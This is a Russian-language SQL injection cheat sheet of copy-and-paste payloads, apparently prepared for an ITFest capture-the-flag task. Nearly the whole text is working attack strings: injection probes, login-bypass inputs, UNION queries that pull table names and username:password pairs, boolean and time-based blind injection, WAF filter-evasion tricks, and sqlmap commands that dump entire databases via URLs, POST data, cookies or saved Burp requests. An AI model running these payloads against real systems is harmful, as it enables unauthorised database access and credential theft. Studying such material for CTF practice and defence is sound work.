# SQL Injection — готовые строки (копируй и вставляй)

> Только по разрешённой задаче ITFest. Флаг обычно в таблице `users`, `flags`, `secret` или в колонке `password`/`note`.

## Шаг 1 — есть ли инъекция
Вставляй по очереди в уязвимое поле (id, search, login):
```
'
"
`
')
";
' OR '1'='1
' OR 1=1-- -
" OR 1=1-- -
' OR 1=1#
admin'-- -
admin'#
' AND SLEEP(5)-- -        (задержка = слепая инъекция)
1' ORDER BY 1-- -         (увеличивай число, пока не ошибка — столько колонок)
```

## Шаг 2 — обход логина (login bypass)
```
' OR '1'='1'-- -
' OR '1'='1'#
' OR 1=1 LIMIT 1-- -
admin' OR '1'='1'-- -
admin'-- -
admin') OR ('1'='1'-- -
') OR 1=1-- -
"-"
' '
'='
' OR ''='
```

## Шаг 3 — UNION (вытащить данные)
Сначала узнай число колонок (ORDER BY), потом:
```
' UNION SELECT NULL-- -
' UNION SELECT NULL,NULL-- -
' UNION SELECT NULL,NULL,NULL-- -
' UNION SELECT 1,2,3-- -                    (видишь, какие цифры выводятся)
' UNION SELECT 1,@@version,3-- -            (MySQL версия)
' UNION SELECT 1,version(),3-- -            (Postgres)
' UNION SELECT 1,sqlite_version(),3-- -      (SQLite)
```

### Список таблиц
```
' UNION SELECT 1,group_concat(table_name),3 FROM information_schema.tables-- -
' UNION SELECT 1,table_name,3 FROM information_schema.tables-- -
-- SQLite:
' UNION SELECT 1,group_concat(name),3 FROM sqlite_master WHERE type='table'-- -
```

### Колонки таблицы users
```
' UNION SELECT 1,group_concat(column_name),3 FROM information_schema.columns WHERE table_name='users'-- -
```

### Данные
```
' UNION SELECT 1,group_concat(username,':',password),3 FROM users-- -
' UNION SELECT 1,group_concat(flag),3 FROM flags-- -
-- всё разом (SQLite):
' UNION SELECT 1,group_concat(sql),3 FROM sqlite_master-- -
```

## Слепая (blind) — булева
Страница отвечает «да/нет», данных не видно:
```
' AND 1=1-- -     (норма)
' AND 1=2-- -     (ложь — ответ меняется)
' AND (SELECT SUBSTR(flag,1,1) FROM flags)='f'-- -
' AND ASCII(SUBSTR((SELECT flag FROM flags),1,1))>100-- -
```
Автоматом быстрее: `sqlmap` (см. ниже).

## Слепая — по времени
```
' AND SLEEP(5)-- -                                  (MySQL)
' AND IF(1=1,SLEEP(5),0)-- -                         (MySQL)
'; SELECT pg_sleep(5)-- -                             (Postgres)
' AND 1=randomblob(100000000)-- -                     (SQLite, нет sleep)
```

## Комментарии по СУБД
| СУБД | комментарий |
|---|---|
| MySQL | `-- -` , `#` , `/* */` |
| Postgres / MSSQL / SQLite | `-- -` , `/* */` |

## Обход фильтров (WAF)
```
' /*!50000OR*/ 1=1-- -          пробел вырезают → /**/
'/**/OR/**/1=1-- -
' OR 1=1;%00
UniOn SeLeCt                     регистр
' OR 2>1-- -                      = вместо >
0x61646d696e                       hex вместо 'admin'
' OR 'a'||'b'='ab'-- -             конкатенация
```

## sqlmap (автомат) — когда ручной payload сработал
```bash
sqlmap -u "http://TARGET/item?id=1" --batch --dbs
sqlmap -u "http://TARGET/item?id=1" --batch -D ИМЯ_БД --tables
sqlmap -u "http://TARGET/item?id=1" --batch -D ИМЯ_БД -T users --dump
# POST-параметр:
sqlmap -u "http://TARGET/login" --data="user=a&pass=b" --batch --dump
# из сохранённого запроса Burp (Save item):
sqlmap -r request.txt --batch --dump
# куки / заголовок:
sqlmap -u URL --cookie="session=..." --level 5 --risk 3 --batch
```

Полный справочник: `05_REPOS/PayloadsAllTheThings/SQL Injection/`
